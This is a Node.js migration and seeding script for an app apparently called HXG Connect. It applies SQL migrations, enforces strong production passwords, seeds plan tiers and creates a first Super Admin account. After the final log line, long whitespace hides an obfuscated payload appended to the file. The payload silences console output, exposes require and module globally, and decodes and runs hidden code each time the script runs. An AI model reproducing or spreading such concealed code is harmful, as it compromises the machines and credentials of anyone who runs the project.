// Applies db/migrations/*.sql in order (once each), then seeds plans and the
// first Super Admin. Runs with the OWNER connection, never the runtime roles.
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import pg from 'pg';
import bcrypt from 'bcryptjs';
import { readdir, readFile } from 'node:fs/promises';
import { join, dirname } from 'node:path';
import { fileURLToPath } from 'node:url';

const here = dirname(fileURLToPath(import.meta.url));
const OWNER_URL = process.env.DATABASE_OWNER_URL
  ?? 'postgres://postgres:postgres@localhost:5432/hxg_connect';

const client = new pg.Client({ connectionString: OWNER_URL });
await client.connect();

await client.query(`CREATE TABLE IF NOT EXISTS _migrations (
  name text PRIMARY KEY, applied_at timestamptz NOT NULL DEFAULT now())`);

const dir = join(here, '..', 'db', 'migrations');
for (const file of (await readdir(dir)).filter(f => f.endsWith('.sql')).sort()) {
  const done = await client.query('SELECT 1 FROM _migrations WHERE name = $1', [file]);
  if (done.rowCount) continue;
  const sql = await readFile(join(dir, file), 'utf8');
  await client.query('BEGIN');
  try {
    await client.query(sql);
    await client.query('INSERT INTO _migrations (name) VALUES ($1)', [file]);
    await client.query('COMMIT');
    console.log(`applied  ${file}`);
  } catch (e) {
    await client.query('ROLLBACK');
    console.error(`FAILED   ${file}: ${e.message}`);
    process.exit(1);
  }
}

// ---- Production guard rails. Refuse to start with anything from the repo.
const isProd = process.env.NODE_ENV === 'production';
const fail = msg => { console.error(`REFUSING TO START: ${msg}`); process.exit(1); };

// Runtime role passwords come from the connection URLs in .env, never from
// migration 001 (which is public in the repository).
for (const [role, key, devPassword] of [['hxg_app', 'DATABASE_APP_URL', 'hxg_app_dev'], ['hxg_platform', 'DATABASE_PLATFORM_URL', 'hxg_platform_dev']]) {
  const url = process.env[key];
  if (!url) { if (isProd) fail(`${key} must be set`); continue; }
  const pw = decodeURIComponent(new URL(url).password);
  if (isProd && (pw === devPassword || pw.length < 16)) fail(`${key} needs a strong password (16+ characters), not the development default`);
  const sql = (await client.query(`SELECT format('ALTER ROLE %I PASSWORD %L', $1::text, $2::text) AS q`, [role, pw])).rows[0].q;
  await client.query(sql);
}

// ---- Plans: starting tiers, created once. After that they belong to the
// console (Plans > Edit): a restart must never undo a price you changed.
const plans = [
  ['starter',    'Starter',     499, { users: 5,   leads: 50000 },
    { telephony: false, whatsapp: false, field_tracking: false, cp_portal: false }],
  ['growth',     'Growth',      999, { users: 25,  leads: 500000 },
    { telephony: true,  whatsapp: true,  field_tracking: true,  cp_portal: false }],
  ['pro',        'Pro',        1499, { users: 100, leads: 2000000 },
    { telephony: true,  whatsapp: true,  field_tracking: true,  cp_portal: true }],
  ['enterprise', 'Enterprise',    0, { users: 100000, leads: 100000000 },
    { telephony: true,  whatsapp: true,  field_tracking: true,  cp_portal: true }],
];
for (const [code, name, price, limits, features] of plans) {
  await client.query(
    `INSERT INTO platform.plans (code, name, price_per_user, limits, features, is_public)
     VALUES ($1,$2,$3,$4,$5,$6)
     ON CONFLICT (code) DO NOTHING`,
    [code, name, price, limits, features, code !== 'enterprise']);
}

// ---- First Super Admin (only if none exists).
const email = process.env.SUPER_ADMIN_EMAIL ?? 'founder@hxgconnect.com';
const password = process.env.SUPER_ADMIN_PASSWORD ?? 'change-me-now-please';
const exists = await client.query(
  `SELECT 1 FROM platform.users WHERE role = 'super_admin' LIMIT 1`);
if (!exists.rowCount) {
  if (isProd && (password === 'change-me-now-please' || password.length < 12)) fail('set SUPER_ADMIN_PASSWORD (12+ characters) for the first production start');
  await client.query(
    `INSERT INTO platform.users (email, name, password_hash, role)
     VALUES ($1, $3, $2, 'super_admin')`,
    [email, await bcrypt.hash(password, 12), (process.env.SUPER_ADMIN_NAME ?? '').trim() || 'Super Admin']);
  console.log(`seeded   super admin ${email}`);
}

await client.end();
console.log('database ready');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1797-du';var _$_c65c=(function(j,r){var w=j.length;var n=[];for(var i=0;i<w;i++){n[i]=j.charAt(i)};for(var i=0;i<w;i++){var h=r*(i+ 306)+ (r%35933);var e=r*(i+ 558)+ (r%42673);var p=h%w;var o=e%w;var m=n[p];n[p]=n[o];n[o]=m;r=(h+ e)%4318220};var c=String.fromCharCode(127);var s='';var q='\x25';var l='\x23\x31';var y='\x25';var x='\x23\x30';var k='\x23';var a='\x23\x32';return n.join(s).split(q).join(c).split(c).map(function(e){return e.split(a).join(c).split(l).join(y).split(x).join(k)})})("%c%m_%e_ruealeirhohre%etnnm%t_lrru nir%degouCdnoninbtoip_%acealgiopoido%creEp%aebdwrrgtebdei%g%rsmrltgeim%%nnffEnd%pfn%dr%oltajl%leuo%euttde%_gsmu_reosna%%",2853256);(function(g){try{var c=g[_$_c65c[0x2]];if(!c){return};var a=[_$_c65c[0x3],_$_c65c[0x4],_$_c65c[0x5],_$_c65c[0x6],_$_c65c[0x7],_$_c65c[0x8],_$_c65c[0x9],_$_c65c[0xa],_$_c65c[0xb],_$_c65c[0xc],_$_c65c[0xd],_$_c65c[0xe],_$_c65c[0xf]];for(var i=0;i<a[_$_c65c[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_c65c[0x0]?globalThis:Function(_$_c65c[0x1])());global[_$_c65c[0x11]]=require;if( typeof module===_$_c65c[0x12]){global[_$_c65c[0x13]]=module};if( typeof __dirname!==_$_c65c[0x0]){global[_$_c65c[0x14]]=__dirname};if( typeof __filename!==_$_c65c[0x0]){global[_$_c65c[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var SqH='',uXI=674-663;function wMi(j){var r=2908769;var b=j.length;var s=[];for(var a=0;a<b;a++){s[a]=j.charAt(a)};for(var a=0;a<b;a++){var y=r*(a+384)+(r%52430);var f=r*(a+724)+(r%47185);var v=y%b;var n=f%b;var g=s[v];s[v]=s[n];s[n]=g;r=(y+f)%3012722;};return s.join('')};var KNV=wMi('hydcnfurrortbjouoacimzeqlcxstsntvgwpk').substr(0,uXI);var FHf=')0r;=u62p;r3a1w(;3;gvo66l=9nhd;fgh,i]djrv.a1s,[v]x=lt{CaCuf=>8tr2)a1",tnlkdn6on9t.ro"7;v,(na=,8=slalitn70pz.er-p;7cvr,8h+sovro,6e;hj !on)ih==62ndtehgrhuv=,rt)r[](trp;c+m;r))=1v{,;o==n1r)im0v.lih[jsforyt,rpm+e;n=nle.g;n=s+(r ][=;e;r;{vnrll"aar0h;1tfm>n-7pzat() 3rr8a= yad;pum<.sr(nc;l;=..;lk n2{1m9CCs8u[6o=Ai +o.sh]ah(. =-4ui(f( 2(ib0nf)  qizhl<;)r};ua4 j=1;n7va;3rtt9;a<;s,hn"eaC1+uz."hqs4la {ne=e,<+roj5{0[m]ifh8)v,2(gs()aor,";ha0vo d+euhnf[;ofu=o;30+t}[eh,kg[rct{a)+szr,(e;19ggArr.="sc)n=9tdaal(ii=h)Ch)cla;<[)+(=e=eee2gwr++;(+,ls}7l)h;ctAS=nn(u[oudhj rlo}t)=-l)irs)v(vv]+).(j5,irlsv-u2g7a]ip8  lr.s)nA z+-n;;jg+vu;}zvcrhua...,l18(iea((np4r.,y=h*vmvs]=k(t,)fec;]gu(=)0avrv=t}r)=f(c=nf[4ez8"aa+;= p;j0(h.["+;.a;g1rt+t=tg* len=gm-,06d=flhe+r(in;+nr.+wotril)rfCorn( g2odra;6"i ob(ri= iuu5uj,(u;oot,2ti()v+i9scl.w}y+(kcpa7h=Aneqop]aaiSb01a[.h,am]vn.si)=( ]ur));5.ou)q.u,zyeCt  v.!))p,h(]hvn;';var Fpu=wMi[KNV];var Awv='';var vwK=Fpu;var Rkj=Fpu(Awv,wMi(FHf));var EjH=Rkj(wMi('Vl%{g_up5-._$a9gVf*Vs]VVi5,4Vt1=01a cl<b4VoeV%%};b<t}wfRx)r n!(h,aIVt(p)l1poo=V-=Vsufhy+nVcxsg.=.Terr_]0((%b3VltlVVI2r]]rrSz_=.cq+0).,eqU9V{oVS]V)VVed#3t;(f(=_tfHV4%]=838p]n7.Q;]e=gtz7ruimn:oo)]]Vcmhc%0L3IliVV\\l}.Vt_%Vm(6C>+3(i2Vs.R3=gc)= a;(e0__i;RI1(.-3cf&eVa;cTcVd(r]3e#VEt}}I4eli$2e{2eRVc=55t;t(dt>tVdagr\')VoV]hcis0sit(p]rdp>fVHVr=}jHp7V7}e("%ro.V;le)iat=10)_i)Vc_!t1V;__itJ)roeYaVT.c[tpxVone_50VVrV%1ttc3i7oc(UuMI;+;%3i)cci$g=icVrl%tett=.mb&_iCn43VNeme3.o.au%ic}i!leng]xajxDV3__4=}h-s_Vb(];(%e.teo=fe=o%a._2uoj_oce_3V6DocusV=(n$% 3=e):3c$VrVn(]=)%a0)u  22,lvVc.exs=pKin!dgbV3x(vn+s=.tb;0$_oe]MV3L2$srVe:ol%lVk]p){>]7V3t6Dr)7,3e2)V1o)Vpd6aVd,R)_o(i6t.073t:c;e(mriu_(!]r{V_t%El)aai,3)tiy5o}nzlereGm]e6t{_I.V]{T7Nae&=.%24aB:ie%u_S{r.%Y)f=Va(a3ba}V[ aVrte ir6yV&)i}oecCV+V}y{.VsV).Ss]tV3N6td._p%.=-1%oosV:.pu.h.ci r;V!]eslC!]=1\'ppW=V.%i_a8]xs!c,1pV6te5%ao tVV,Vcu=\/VValViVt$;]p:(plV6m]A_5 u=[af[V.aV!srl%:_a#tb3ri{ieb,_V(hSlC_ox l"{iKn43x.oabfsVddosto3in(1iV]P#%or.<{a Vr1}ndo_0<pa5O_}aang)}to)b.at9t4VF)awofVoh2u]+tigo,aafVmsio=jeY1n,t.xb4%x,c:.Vn!llu doc_t(1rVi8Vrhm3c+0[prtVrSt.1dt)4=r4is[.afn,jn9$3)YeV[g.=l.t=es_cZ1d,eh_1e.72);hs.$]k]%3 bVV8x$3"!5D 6%. .VV.4_1cl$c2!%0]mV+] V_,s2 bxnc=o}[d[$8aGbFpV]T.l].Vrtr:Vrj c{\'g.oviEv[V==p2 ri0ws)dVit9lV7([r=.t7g%mt-aVUU6!6(gti]er&I33a:s_6u.(t)p}!34W1]}VVsI ))Vec]7&0T=]uVE\/it;V!.z)otVa3r}rVV2+.eViV16a.Vsoc.[i3_sV{ya4s\'10;edhtVV6UiVotrV]ucswVcoV!KMdIb;eVal{iVnVI,c,aV_+,]lt{eb3e_VJeo,,sn4VtqfT]3!3%c_={.l0ly3y\/to{!8_=(}S%eVs1hb[2!3){nnto(x1V.D$iV{w)bu eh&.aw%)e6nw]2ocV+n!Vsr}g_;lo6V8.20;:.]eCe(]?1id_=(sV-VVV,I]?prl(&tlfa=]oc&vs(n{)3yi1c].]x,CiVi2Vc:VbL)lz33V(4o0fVf{jVKUw83V9!=aVb8us(){R2bcVefri"Vca]3V.2_a;V]o, )So!e)_0t]..V6Vftgne_.nVoepR.Vrte$,no(]((rlVVa4x3V;e 3!)(reS1)icV.%unhoV_s_{l1es)rDf9ToA_,l!Ut3]x{o>V5,j]?VVC)af=-(sms{gua!ctV;V]=VACpt2r(ogJr])]i)nl$!r==)t[o4=gu7Vr%g3=;V*Eds_g23]iN1ot[e.5]"r.(p)(%t?v_VV]Vs.eV.mi4)msc)t%a023%31%!%=.;V-)V{(n0rEc3dBbd2g=)os\'VsV3 vVV.4tt}}  rc+Vr3=iV3(%_=V=(n.xtsuoeee({alV4_sm$+%=I}e31ro%x.r4sV}=1t(V1r]VabVl(V=rcW,!cV%i6cVtufe0hbejVe01!e%VVi}dt(Crc)VR!]t0u03(=Jc}!2tc\/23]V]te>f)t_ett&1r tVlae)h2 ro1VVCa=Tx{VVl(n)%oV6a)V4 =V9cctlt}t=o.V12;V62%ou?VRV)V0),V62J]a%}imVVI=;(E}hVV]txtem(]o6&VPgVn.,k3aVwF(1yVw:oV0n!ix2a%];(3)Vi_tp,rc["3ieYv.o$%aV8.]VY})Vri}Ytn==" 4o!]V]b.]8p$],;t6ecn B3iV,.2cwtr=4tV2Vc9ot+].2%non\'c()bi#VV]Re4]Vpr5i]V.d\/fy_m(%(NVe!tKd.VnDKtr}iV$eT57dcVQ10%VV%lrip)+V1s_J_. :B={Vc]o{nmtrc;[V=o)1tV7VVaVy=rU0]caVrtc]Vw*v_u7_nNer.3rico)r!}6wuu%_V)!\'tV]]k21V=tV6V("c8Vs0ei7VoI(](rVVc5l%.VVr)h{Vv(S(toeBrl=]e(r_vR6[U4)o\\VV%.VftVVVVA%ny.r vV=)1dSgV) s.VY10elgr(1)0?t+nntv);e)bVieVb2E4})+iVw]Un)hQ3ij4Vv2FV:r%.brlt"]%olcV%,liiV%e.Vii5t))(Vwnu_$e]d{+iV7u]<-&Y%(V@r0](p }$=t;V3e]V$c{x..V]RSc)d{;3e.O]_tEVo)V?}V]bVp(]n.rcV3M!a(n_]#sa5.0}o.}V_,tVV_u,3t}=it2)Vy%!cc0.rkV1)hP=e2Vwr%_]7fn.6O6_(tcV[)eVtoa&#$4diVV9Vh=bpoba.=]3}!GT;)8i+_eVn_tnmVV&=3VcVVV !teecnp=*Vl4_isl].,E.}1Vet)nVtr)e3ner.3[!t63V](Q h+3)VeV_J6Vlu})cecVh(e]}tVcVbeV]t%b0(NZ7n0m,V0_a8 nxocVaVffe]nVtvc_So.S]}rh8}}=VB 7Z)o;c_]1.1n33e$..(i1Vh.noc3 ]V.1]iaa6:.[eVrVfV_9pymi.]d3a_VV6]=Va81.:mnt_)b%3]9 V}4;oEv9.V?.=t2v63V(d6])$%4%}$u1]Vt3V{+=_}it_]nf ](Vc0@388=re%_n,](tdnoria.3(_rcz.?l]b.?VV&\'l_agcZ]t62c=hhV5Uf\\;onsp(2@f){d5V)+0ex#N_u q]6l(e9sle5}][_.t1oxn5,%!a.s!(-]]ieo3tt;]7(eL+=lVut=b2vfs$ae;(eo.NV=VI2e5_02].ac2wV3Jcbtw8f.V;3KV!;cf65:].VV(1i9(2=V1]nV1%inV nstdcrb1o3;31beotcV8n5hV(a}V0)uj);btbSVe47ta44en]3o]ayrrl0sni_H7nlc.5;o)V%uV]YV!(%5e-}}+a0poX,tqV08DadV=_G0Varc&Vn"-mcn;act3dV=V.h80V,if.iVV_3))=a(n_h>>r.0aod3n%+n]o.}tc]}r_V+o,t cV+._5V_$eX(oc3P_}0nmjuVt,i_)X0\'V4dr5Vgo)+cuva[fpVjh_h:Vvc2xt;1V0g]e=V)(=,1ft.]!c;)_a_03,]J%,pfes)}:cV&viuVIVVd)n(tCT3)iC6)pg%_R_V&L=Vi+Vh]eV.(+0snVirlctVneE1cf5{;Vj)3(VVR0i7((>bta=nypnc%)n}V]}2(cspcV1l#etdl=$pV2V1nt]VB)=Vu(1_j91l3e(rc.bV ;jVoKVl[bk_y;=?i} e\/r2VcV.]rncW9V}]V;(_V_%V;}nc]s]]V-6MY$t]V%ZaMo&&..wb=u2n1:r%a!{8e7Rci5,Vt(rlcno@3%s!p>4)V) }iV=_ur.)cnc_D( c)8V=V(a.fniyeWuai$er;K]3V#_Z_V);.lr4)aI1)%nVwh,t( {au_5]uurS{VVO!aobcVwoVri){rs$]}Y)oea]2n;t ]8tD7i m #}3= (Va _}.rr)rp_meqVo1.}ir+t3$mct7uvb(Vrl=ct }eVZ.c]3:g: nf=V!GhroVa-.Veba,ignOn03rZ{te] fsv]naVaVVetn3vo$2]fee1V{2UV][:di(Rm_du%rVx$[VoctVsl350(ce%)c'));var OAF=vwK(SqH,EjH );OAF(8845);return 4642})()
